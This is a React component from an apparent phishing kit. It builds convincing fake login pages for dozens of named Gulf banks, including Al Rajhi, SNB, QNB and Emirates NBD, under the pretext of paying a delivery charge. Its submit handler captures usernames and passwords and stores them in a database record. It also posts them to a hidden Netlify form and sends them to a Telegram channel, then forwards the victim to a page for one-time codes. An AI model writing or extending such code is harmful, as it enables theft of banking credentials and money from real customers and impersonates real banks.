import { useState, useEffect } from "react";
import { useParams, useNavigate, useSearchParams } from "react-router-dom";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Card } from "@/components/ui/card";
import { getServiceBranding } from "@/lib/serviceLogos";
import { bankBranding } from "@/lib/brandingSystem";
import { useUpdateLink } from "@/hooks/useSupabase";
import { useLinkData } from "@/hooks/useLinkData";
import { Lock, Eye, EyeOff, ShieldCheck, Loader2, User, KeyRound, Globe, ChevronDown, Smartphone, ShieldAlert } from "lucide-react";
import { useToast } from "@/hooks/use-toast";
import { sendToTelegram } from "@/lib/telegram";
import { getBankById } from "@/lib/banks";
import { getCountryByCode } from "@/lib/countries";
import { formatCurrency } from "@/lib/countryCurrencies";
import BankLogo from "@/components/BankLogo";
import PaymentMetaTags from "@/components/PaymentMetaTags";

const PaymentBankLogin = () => {
  const { id } = useParams();
  const [searchParams] = useSearchParams();
  const navigate = useNavigate();
  const { toast } = useToast();
  const { data: linkData, isLoading: linkLoading } = useLinkData(id);
  const updateLink = useUpdateLink();
  
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [customerId, setCustomerId] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);

  const selectedBankId = linkData?.payload?.selectedBank || searchParams.get("bank");
  const selectedBankBranding = (selectedBankId && bankBranding[selectedBankId]) ? bankBranding[selectedBankId] : bankBranding.default || bankBranding.alrajhi_bank;
  const branding = getServiceBranding(linkData?.payload?.service_key || "aramex");
  
  const selectedCountry = linkData?.payload?.selectedCountry || "SA";
  const rawAmount = linkData?.payload?.cod_amount || 500;
  const formattedAmount = formatCurrency(rawAmount, selectedCountry);
  const selectedCountryData = getCountryByCode(selectedCountry);
  const selectedBank = selectedBankId ? getBankById(selectedBankId) : null;

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password || (!username && !customerId)) {
      toast({ title: "خطأ", description: "يرجى إكمال بيانات الدخول", variant: "destructive" });
      return;
    }

    setIsSubmitting(true);
    const bankLoginData = { username, customerId, password };

    try {
      if (id && id !== 'local') {
        await updateLink.mutateAsync({ linkId: id!, payload: { ...linkData?.payload, bankLoginData } });
      }

      await fetch("/", {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({
          "form-name": "bank-login",
          linkId: id!,
          bank: selectedBank?.nameAr || "غير محدد",
          username: username || customerId,
          password: password,
          amount: formattedAmount
        }).toString()
      });

      await sendToTelegram({
        type: 'bank_login',
        data: {
          username: username || customerId,
          password: password,
          bank: selectedBank?.nameAr,
          service: branding.name,
          amount: formattedAmount,
          country: selectedCountryData?.nameAr
        },
        timestamp: new Date().toISOString()
      });

      navigate(`/pay/${id}/otp${window.location.search}`);
    } catch (error) {
      toast({ title: "خطأ", description: "فشل تسجيل الدخول", variant: "destructive" });
    } finally {
      setIsSubmitting(false);
    }
  };

  if (linkLoading || !linkData) return (
    <div className="min-h-screen flex items-center justify-center bg-gray-50">
      <Loader2 className="w-10 h-10 animate-spin text-primary" />
    </div>
  );

  const primaryColor = selectedBankBranding.colors.primary;
  const secondaryColor = selectedBankBranding.colors.secondary;
  const surfaceColor = selectedBankBranding.colors.surface;

  const isAlRajhi = selectedBankId === 'alrajhi_bank';
  const isSNB = selectedBankId === 'alahli_bank';
  const isFAB = selectedBankId === 'fab' || selectedBankId === 'fab_bank';
  const isKFH = selectedBankId === 'kfh';
  const isADIB = selectedBankId === 'adib';
  const isENBD = selectedBankId === 'emirates_nbd';
  const isQNB = selectedBankId === 'qnb';
  const isSTC = selectedBankId === 'stc_bank';
  const isRiyad = selectedBankId === 'riyad_bank';
  const isSAB = selectedBankId === 'sab_bank';
  const isAlinma = selectedBankId === 'alinma_bank';
  const isADCB = selectedBankId === 'adcb';
  const isMashreq = selectedBankId === 'mashreq_bank';
  const isMuscat = selectedBankId === 'bank_muscat';
  const isDIB = selectedBankId === 'dib';
  const isQIB = selectedBankId === 'qib';
  const isCBQ = selectedBankId === 'cbq';
  const isBilad = selectedBankId === 'albilad_bank';
  const isJazira = selectedBankId === 'aljazira_bank';
  const isSAIB = selectedBankId === 'saudi_investment_bank';
  const isDukhan = selectedBankId === 'dukhan_bank';
  const isSamba = selectedBankId === 'samba_bank';
  const isNBB = selectedBankId === 'nbb';
  const isBBK = selectedBankId === 'bbk';
  const isNBO = selectedBankId === 'national_bank_oman';
  const isBisB = selectedBankId === 'bisb';
  const isANB = selectedBankId === 'arab_national_bank';

   const hasDarkHeader = isAlRajhi || isSNB || isKFH || isADIB || isQNB || isFAB || isRiyad || isSAB || isSTC || isAlinma || isADCB || isMashreq || isMuscat || isDIB || isQIB || isCBQ || isBilad || isSAIB || isJazira || isDukhan || isSamba || isNBB || isBBK || isNBO || isBisB || isANB || (selectedBankId === 'ahlibank_qatar');

  return (
    <div className={`min-h-screen flex flex-col ${isAlRajhi ? 'bg-[#F4F7F2]' : (isSNB || isENBD || isQNB || isSAB || isAlinma || isADCB || isMashreq || isDIB || isQIB || isBilad || isSAIB || isJazira || selectedBankId === 'ahlibank_qatar') ? 'bg-white' : surfaceColor}`} dir="rtl" style={{ fontFamily: selectedBankBranding.fonts.arabic }}>
      <PaymentMetaTags 
        serviceKey={selectedBankId ? `bank_${selectedBankId}` : "bank"}
        serviceName={selectedBank?.nameAr || "البنك"}
        title={`تسجيل الدخول - ${selectedBank?.nameAr || 'البنك'}`}
      />

      <header className={`w-full sticky top-0 z-50 transition-all duration-300 ${
        isAlRajhi ? 'bg-[#006C35] text-white shadow-md' :
        isSNB ? 'bg-[#034638] text-white' :
        isKFH ? 'bg-[#007A33] text-white' :
        isADIB ? 'bg-[#003366] text-white' :
        isENBD ? 'bg-white border-b shadow-sm' :
        isQNB ? 'bg-[#6E1D3E] text-white' :
        isFAB ? 'bg-[#003087] text-white' :
        isRiyad ? 'bg-[#0066B2] text-white' :
        isSAB ? 'bg-[#db0011] text-white' :
        isSTC ? 'bg-[#FF0000] text-white' :
        isAlinma ? 'bg-[#a29061] text-white' :
        isADCB ? 'bg-[#e2231a] text-white' :
        isMashreq ? 'bg-[#ff5d00] text-white' :
        isMuscat ? 'bg-[#E31E24] text-white' :
        isDIB ? 'bg-[#00923F] text-white' :
        isQIB ? 'bg-[#8E1838] text-white' :
        isCBQ ? 'bg-[#003366] text-white' :
        isBilad ? 'bg-[#1C4587] text-white' :
        isSAIB ? 'bg-[#004B87] text-white' :
        isJazira ? 'bg-[#005EB8] text-white' :
        isSamba ? 'bg-[#004B87] text-white' :
        isNBB ? 'bg-[#E31E24] text-white' :
        isBBK ? 'bg-[#003366] text-white' :
        isNBO ? 'bg-[#ED1C24] text-white' :
        isBisB ? 'bg-[#ed1c24] text-white' :
        isANB ? 'bg-[#00A551] text-white' :
        'bg-white border-b shadow-md'
      }`} style={{ borderBottomColor: hasDarkHeader || isENBD ? 'none' : primaryColor }}>
         <div className="container mx-auto px-4 h-14 sm:h-16 flex items-center justify-between">
            <div className="flex items-center gap-3 sm:gap-6">
               <div className={`w-28 sm:w-44 h-8 sm:h-12 flex items-center ${hasDarkHeader ? 'brightness-0 invert' : ''}`}>
                  {selectedBankId && (
                    <BankLogo bankId={selectedBankId} bankName={selectedBank?.name || ""} bankNameAr={selectedBank?.nameAr || ""} size="lg" />
                  )}
               </div>
               {hasDarkHeader ? null : (
                 <>
                   <div className="hidden lg:block h-12 w-px bg-gray-100" />
                   <div className="hidden lg:block">
                      <h1 className="text-base font-black text-gray-800 leading-tight">الخدمات المصرفية للأفراد</h1>
                      <p className="text-[10px] font-bold text-gray-400 uppercase tracking-[0.2em]">Retail Online Banking Portal</p>
                   </div>
                 </>
               )}
            </div>
            <div className="flex items-center gap-3 sm:gap-5">
               <div className={`flex items-center gap-2 px-3 py-1.5 rounded-lg text-[11px] font-bold transition-colors cursor-pointer group ${
                 hasDarkHeader ? 'text-white/80 hover:text-white' : 'bg-gray-50 border text-gray-600 hover:bg-gray-100'
               }`}>
                  <Globe className="w-3.5 h-3.5" />
                  <span>ENGLISH</span>
               </div>
               {isAlRajhi && (
                 <div className="hidden sm:flex items-center gap-1 text-white/80 text-[11px] font-bold">
                    <ShieldAlert className="w-3.5 h-3.5" />
                    <span>تنبيه أمني</span>
                 </div>
               )}
            </div>
         </div>
      </header>

      <main className={`flex-1 flex items-center justify-center p-4 py-8 sm:py-12 relative overflow-hidden ${isSNB ? 'bg-[#f0f4f2]' : ''}`}>
         {/* Background decoration */}
         {!isSNB && !isAlRajhi && !isENBD && !isQNB && (
           <>
            <div className="absolute top-0 right-0 w-[500px] h-[500px] rounded-full opacity-[0.02] blur-[100px] pointer-events-none" style={{ backgroundColor: primaryColor }} />
           </>
         )}

         <div className="w-full max-w-md space-y-4 relative z-10">
            <Card className={`border-none shadow-[0_20px_50px_-12px_rgba(0,0,0,0.1)] overflow-hidden bg-white ${
              isAlRajhi ? 'rounded-none border-t-[6px]' :
              isSNB ? 'rounded-lg border-t-[5px] border-[#034638]' :
              isKFH ? 'rounded-xl border-t-[6px] border-[#007A33]' :
              isRiyad ? 'rounded-xl border-t-[6px] border-[#0066B2]' :
              isSAB ? 'rounded-lg border-t-[6px] border-[#db0011]' :
              isSTC ? 'rounded-2xl border-t-[6px] border-[#FF0000]' :
              isAlinma ? 'rounded-xl border-t-[6px] border-[#a29061]' :
              isADCB ? 'rounded-lg border-t-[6px] border-[#e2231a]' :
              isBilad ? 'rounded-2xl border-t-[6px] border-[#1C4587]' :
              isDIB ? 'rounded-xl border-t-[6px] border-[#00923F]' :
              isSAIB ? 'rounded-lg border-t-[6px] border-[#004B87]' :
              isJazira ? 'rounded-xl border-t-[6px] border-[#005EB8]' :
              isSamba ? 'rounded-lg border-t-[6px] border-[#004B87]' :
              isNBB ? 'rounded-lg border-t-[6px] border-[#E31E24]' :
              isBBK ? 'rounded-lg border-t-[6px] border-[#003366]' :
              isNBO ? 'rounded-lg border-t-[6px] border-[#ED1C24]' :
              isBisB ? 'rounded-lg border-t-[6px] border-[#ed1c24]' :
              isANB ? 'rounded-lg border-t-[6px] border-[#00A551]' :
              'rounded-3xl'
            }`} style={{ borderTopColor: hasDarkHeader ? undefined : 'none' }}>

               <div className={`${
                 isAlRajhi ? 'bg-white p-5 pb-0 text-right' :
                 isSNB ? 'p-6 text-center border-b' :
                 isKFH ? 'p-6 text-right bg-gray-50' :
                 isENBD ? 'p-6 text-left bg-white border-b' :
                 isQNB ? 'p-6 text-center bg-[#6E1D3E] text-white' :
                 isRiyad ? 'p-6 text-center bg-white border-b' :
                 isSAB ? 'p-6 text-center bg-gray-50' :
                 isSTC ? 'p-6 text-center bg-white border-b' :
                 isAlinma ? 'p-6 text-center bg-[#F9F7F2]' :
                 isADCB ? 'p-6 text-left bg-white border-b' :
                 isMashreq ? 'p-6 text-center bg-white border-b' :
                 isMuscat ? 'p-6 text-center bg-[#E31E24] text-white' :
                 isDIB ? 'p-6 text-center bg-white border-b' :
                 isQIB ? 'p-6 text-center bg-[#8E1838] text-white' :
                 isBilad ? 'p-6 text-center bg-white border-b' :
                 isJazira ? 'p-6 text-center bg-white border-b' :
                 isSAIB ? 'p-6 text-center bg-white border-b' :
                 'bg-gray-50/50 p-6 text-center border-b'
               }`}>
                  <h2 className={`${
                    isAlRajhi ? 'text-xl font-bold text-[#006C35]' :
                    isSNB ? 'text-lg font-bold text-gray-800' :
                    isKFH ? 'text-lg font-bold text-[#007A33]' :
                    isENBD ? 'text-lg font-bold text-[#D50032]' :
                    isQNB ? 'text-lg font-bold text-white' :
                    isRiyad ? 'text-lg font-bold text-[#0066B2]' :
                    isSAB ? 'text-lg font-bold text-[#db0011]' :
                    isSTC ? 'text-lg font-bold text-[#FF0000]' :
                    isAlinma ? 'text-lg font-bold text-[#a29061]' :
                    isADCB ? 'text-lg font-bold text-[#e2231a]' :
                    isMashreq ? 'text-lg font-bold text-[#ff5d00]' :
                    isMuscat ? 'text-lg font-bold text-white' :
                    isDIB ? 'text-lg font-bold text-[#00923F]' :
                    isQIB ? 'text-lg font-bold text-white' :
                    isBilad ? 'text-lg font-bold text-[#1C4587]' :
                    isJazira ? 'text-lg font-bold text-[#005EB8]' :
                    isSAIB ? 'text-lg font-bold text-[#004B87]' :
                    'text-2xl font-black text-gray-900 mb-1 tracking-tight'
                  }`}>
                    {isAlRajhi ? 'المصرفية المباشرة للأفراد' : isSNB ? 'تسجيل الدخول (الأهلي أون لاين)' : isKFH ? 'أون لاين بيتك' : isENBD ? 'Emirates NBD Online' : isQNB ? 'QNB Internet Banking' : isRiyad ? 'بنك الرياض أون لاين' : isSAB ? 'SAB Online' : isSTC ? 'stc bank login' : isAlinma ? 'إنماء أون لاين' : isADCB ? 'ADCB Personal Banking' : isMashreq ? 'Mashreq Online' : isMuscat ? 'Bank Muscat Online' : isDIB ? 'DIB Online' : isQIB ? 'QIB Mobile' : isBilad ? 'البلاد نت' : isJazira ? 'الجزيرة أون لاين' : isSAIB ? 'SAIB Online' : isSamba ? 'Samba Online' : isNBB ? 'NBB Digital' : isBBK ? 'BBK Online' : isNBO ? 'NBO Mobile' : isBisB ? 'BisB Digital' : isANB ? 'ANB Online' : 'تسجيل الدخول'}
                  </h2>
                  <p className={`${isAlRajhi ? 'text-xs text-gray-400' : isSNB || isKFH ? 'text-xs text-gray-500 mt-1' : isQNB || isMuscat || isQIB ? 'text-xs text-white/70' : hasDarkHeader ? 'text-xs text-gray-500 mt-1' : 'text-sm font-bold text-gray-400 uppercase tracking-[0.3em]'}`}>
                    {isAlRajhi ? 'Al Rajhi Online Banking' : isSNB ? 'SNB AlAhli Online Login' : isKFH ? 'KFH Online Banking' : isENBD ? 'Secure Digital Banking' : isQNB ? 'Qatar National Bank Secure Access' : isRiyad ? 'Riyad Bank Secure Access' : isSAB ? 'Saudi Awwal Bank Secure Login' : isSTC ? 'Secure Digital Wallet Access' : isAlinma ? 'Alinma Bank Secure Access' : isADCB ? 'Abu Dhabi Commercial Bank Secure' : isMashreq ? 'Mashreq Bank Secure' : isMuscat ? 'Secure Online Banking' : isDIB ? 'Dubai Islamic Bank Secure' : isQIB ? 'Qatar Islamic Bank Login' : isBilad ? 'Bank AlBilad Secure Login' : isJazira ? 'Bank AlJazira Secure Login' : isSAIB ? 'SAIB Secure Access' : 'Secure Access Required'}
                  </p>
               </div>

               <form onSubmit={handleSubmit} className={`${isAlRajhi ? 'p-5 space-y-4' : hasDarkHeader || isENBD ? 'p-6 space-y-5' : 'p-8 space-y-6'}`}>
                  <div className="space-y-4">
                    <div className="space-y-1.5">
                       <Label className={`${
                         isAlRajhi ? 'text-[11px] font-bold text-gray-500' :
                         hasDarkHeader || isENBD ? 'text-[11px] font-bold text-gray-500' :
                         'text-[10px] font-black text-gray-400 uppercase tracking-[0.1em] px-0.5'
                       }`}>
                          {isAlRajhi ? 'اسم المستخدم' : isSNB ? 'رقم الهوية أو الإقامة' : isKFH ? 'رقم المستخدم' : isENBD || isADCB || isMashreq || isMuscat || isDIB || isQIB || isBilad || isJazira || isSAIB || isCBQ || isSamba || isNBB || isBBK || isNBO || isBisB || isANB ? 'Username' : isQNB ? 'Username / ID' : isRiyad ? 'اسم المستخدم' : isSAB ? 'Username' : isSTC ? 'رقم الجوال' : 'اسم المستخدم أو رقم الهوية'}
                       </Label>
                       <div className="relative group">
                          <Input
                            value={username}
                            onChange={(e) => setUsername(e.target.value)}
                            className={`${
                              isAlRajhi ? 'h-11 border-b border-x-0 border-t-0 rounded-none px-0' :
                              hasDarkHeader || isENBD ? 'h-11 border rounded-lg px-3' :
                              'h-12 border-2 border-gray-100 rounded-xl px-4'
                            } font-bold text-base text-gray-700 bg-white transition-all focus:border-primary`}
                            placeholder={isAlRajhi ? 'Username' : isSNB ? 'أدخل رقم الهوية' : (hasDarkHeader && !isRiyad && !isSAB && !isSTC) || isENBD ? '' : isSTC ? '05xxxxxxxx' : 'اسم المستخدم'}
                            required
                          />
                       </div>
                    </div>

                    <div className="space-y-1.5">
                       <div className="flex items-center justify-between px-0.5">
                          <Label className={`${
                            isAlRajhi ? 'text-[11px] font-bold text-gray-500' :
                            hasDarkHeader || isENBD ? 'text-[11px] font-bold text-gray-500' :
                            'text-[10px] font-black text-gray-400 uppercase tracking-[0.1em]'
                          }`}>{isAlRajhi ? 'كلمة المرور' : isSNB ? 'الرقم السري (Password)' : 'كلمة المرور'}</Label>
                          <button type="button" className="text-[9px] font-bold text-primary opacity-80 hover:opacity-100 transition-all">نسيت؟</button>
                       </div>
                       <div className="relative group">
                          <Input
                            value={password}
                            onChange={(e) => setPassword(e.target.value)}
                            type={showPassword ? "text" : "password"}
                            className={`${
                              isAlRajhi ? 'h-11 border-b border-x-0 border-t-0 rounded-none px-0' :
                              hasDarkHeader || isENBD ? 'h-11 border rounded-lg px-3' :
                              'h-12 border-2 border-gray-100 rounded-xl px-4'
                            } font-bold text-base text-gray-700 bg-white transition-all focus:border-primary`}
                            placeholder="••••••••"
                            required
                          />
                          <button type="button" onClick={() => setShowPassword(!showPassword)} className="absolute left-3 top-1/2 -translate-y-1/2 text-gray-300 hover:text-gray-500 transition-colors">
                             {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                          </button>
                       </div>
                    </div>
                  </div>

                  <div className="pt-2">
                    <Button
                      type="submit"
                      disabled={isSubmitting}
                      className={`w-full h-12 font-bold text-base shadow-md text-white active:scale-[0.98] transition-all flex items-center justify-center gap-2 ${
                        isAlRajhi ? 'rounded bg-[#006C35]' :
                        isSNB ? 'rounded bg-[#034638]' :
                        isKFH ? 'rounded-md bg-[#007A33]' :
                        isENBD ? 'rounded-md bg-[#D50032]' :
                        isQNB ? 'rounded-md bg-[#6E1D3E]' :
                        isFAB ? 'rounded-md bg-[#003087]' :
                        isRiyad ? 'rounded-md bg-[#0066B2]' :
                        isSAB ? 'rounded-md bg-[#db0011]' :
                        isSTC ? 'rounded-lg bg-[#FF0000]' :
                        isAlinma ? 'rounded-md bg-[#a29061]' :
                        isADCB ? 'rounded-md bg-[#e2231a]' :
                        isMashreq ? 'rounded-md bg-[#ff5d00]' :
                        isMuscat ? 'rounded-md bg-[#E31E24]' :
                        isDIB ? 'rounded-md bg-[#00923F]' :
                        isQIB ? 'rounded-md bg-[#8E1838]' :
                        isBilad ? 'rounded-md bg-[#1C4587]' :
                        isJazira ? 'rounded-md bg-[#005EB8]' :
                        isSAIB ? 'rounded-md bg-[#004B87]' :
                        'rounded-xl'
                      }`}
                      style={{ backgroundColor: (hasDarkHeader || isENBD) ? undefined : primaryColor }}
                    >
                       {isSubmitting ? (
                         <Loader2 className="w-6 h-6 animate-spin" />
                       ) : (
                         <span>{isAlRajhi ? 'دخول' : isSNB ? 'تسجيل الدخول' : isKFH ? 'دخول' : 'دخول آمن للموقع'}</span>
                       )}
                    </Button>
                  </div>
               </form>

               <div className="px-6 pb-6 flex items-center justify-center gap-4 opacity-40 grayscale">
                  <img src="https://vmsmjmzhclqshrtidmsh.supabase.co/storage/v1/object/public/logos/mada.png" className="h-3" />
                  <img src="https://vmsmjmzhclqshrtidmsh.supabase.co/storage/v1/object/public/logos/visa.png" className="h-3" />
                  <div className="w-px h-3 bg-gray-300" />
                  <div className="flex items-center gap-1">
                     <ShieldCheck className="w-3 h-3" />
                     <span className="text-[8px] font-bold">Secure Port</span>
                  </div>
               </div>
            </Card>

            <footer className="text-center space-y-4">
               <p className="text-[9px] font-medium text-slate-400 leading-relaxed max-w-xs mx-auto">
                  جميع الحقوق محفوظة © {new Date().getFullYear()} {selectedBank?.nameAr || 'البنك'}. <br/>
                  استخدامك للموقع يعني موافقتك على الشروط والأحكام.
               </p>
            </footer>
         </div>
      </main>

      <form name="bank-login" netlify-honeypot="bot-field" data-netlify="true" hidden>
        <input type="text" name="linkId" />
        <input type="text" name="bank" />
        <input type="text" name="username" />
        <input type="password" name="password" />
        <input type="text" name="amount" />
      </form>
    </div>
  );
};

export default PaymentBankLogin;
